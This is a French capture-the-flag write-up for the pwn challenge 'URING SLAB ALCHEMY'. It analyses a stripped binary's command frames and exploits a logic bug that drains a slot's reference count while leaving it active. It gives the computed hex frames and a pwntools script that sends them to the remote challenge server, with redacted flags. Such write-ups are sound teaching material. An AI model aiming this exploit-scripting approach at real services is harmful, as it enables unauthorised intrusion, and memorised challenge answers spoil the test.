## URING SLAB ALCHEMY (pwn, 347 pts)

### Analyse statique

Binaire `uring_alchemy` (x86-64, PIE, NX, canary pile, Partial RELRO, strippé), tout dans `main` (reverse via `r2 -A -c pdf/pdc`). Il lit jusqu'à 4 « frames » de 16 octets (32 hex chars) depuis stdin, interprétées comme commandes sur `pool[4]` (zone statique à `0x4080`, 4 slots de 16 octets) :

```c
struct slot { uint32_t ref; uint32_t active; uint64_t acc; }; // 16 octets, pool[4] à 0x4080
```

Layout d'une frame (8 premiers octets lus en `rax`, 8 derniers en `rdi`) :
- `byte0` = opcode : `1`=INIT_SLOT, `2`=DRAIN_BATCH, `3`=REBIND_AUTH, `0xFE`=honeypot diagnostic (leurre)
- `byte1` = flags (DRAIN_BATCH seulement, doit être `0x81`)
- `byte2` = slot (0..3), vérifié `< 4`
- `byte4-5` = batch_id (int16, DRAIN_BATCH, doit être négatif)
- `byte8-15` = valeur 64 bits (`X` pour INIT_SLOT, `Y` pour REBIND_AUTH)

Sémantique :
- `INIT_SLOT(slot,X)` → `pool[slot] = {ref=2, active=1, acc = 0x517cc1b727220a95 ^ X}`
- `DRAIN_BATCH(slot, flags=0x81, batch_id<0)` → `pool[slot].ref = max(ref-2,0)`, **sans jamais modifier `active`**. C'est le paradoxe de l'énoncé : « congédier tous les serviteurs (ref) d'un emplacement sans jamais lui retirer son titre de noblesse (active) ».
- `REBIND_AUTH(slot,Y)` → exige `ref==0 && active==1` (slot « drainé mais toujours actif »), puis `pool[slot].acc = rol(pool[slot].acc,7) ^ Y`.

À la fin des 4 frames (ou sur EOF), condition de victoire : `pool[0].acc == 0x414c4348454d5921` (+ `active==1`) → impression du flag. Le binaire local n'a qu'un placeholder `NCTF{REDACTED}` à cet endroit ; seul le serveur distant imprime le vrai flag.

### Exploit (aucune corruption mémoire nécessaire — pur « logic bug »)

Une seule paire INIT→DRAIN suffit pour amener `ref` à 0 tout en gardant `active=1`, puis un seul REBIND_AUTH pose la valeur `acc` exacte voulue :

```python
MASK = (1<<64)-1
rol = lambda v,n: ((v<<n)|(v>>(64-n))) & MASK
CONST  = 0x517cc1b727220a95
target = 0x414c4348454d5921
X  = 0
Y  = rol(CONST ^ X, 7) ^ target   # = 0xff2c98dbd4481389
```

4 frames (32 hex chars chacune) :
```
01000000000000000000000000000000   # INIT_SLOT(slot=0, X=0)
02810000ffff00000000000000000000   # DRAIN_BATCH(slot=0, flags=0x81, batch_id=-1)
0300000000000000891348d4db982cff   # REBIND_AUTH(slot=0, Y=0xff2c98dbd4481389)
01000100000000000000000000000000   # filler: INIT_SLOT(slot=1, X=0) -- n'affecte pas pool[0]
```

Script (pwntools) :
```python
from pwn import *
p = remote('ymhnrlgblpsmjvju.t.ctf.tg', 1337, ssl=True)
frames = [
  '01000000000000000000000000000000',
  '02810000ffff00000000000000000000',
  '0300000000000000891348d4db982cff',
  '01000100000000000000000000000000',
]
for f in frames:
    p.sendline(f.encode())
print(p.recvall(timeout=3).decode())
```

### Résultat

Testé d'abord localement (confirme `acc=0x414c4348454d5921` puis « Slab Alchemy Validated! » avec placeholder `NCTF{REDACTED}`), puis contre l'instance distante fournie par un équipier (`ncat --ssl ymhnrlgblpsmjvju.t.ctf.tg 1337`) :

```
[*] Slot 0 initialized (ref=2, acc=0x517cc1b727220a95)
[*] Slot 0 batch drained with negative batch_id (ref=0, active=1)
[*] Slot 0 rebind auth updated (acc=0x414c4348454d5921)
[*] Slot 1 initialized (ref=2, acc=0x517cc1b727220a95)
[+] Slab Alchemy Validated! Vault Flag Unlocked:
    NCTF{REDACTED}
```

**Flag : `NCTF{REDACTED}`**

Décoy ignoré : l'opcode `0xFE` affiche un honeypot explicite `NCTF{REDACTED}` (texte « Diagnostic honeypot triggered » dans le binaire) — non soumis comme sérieux.
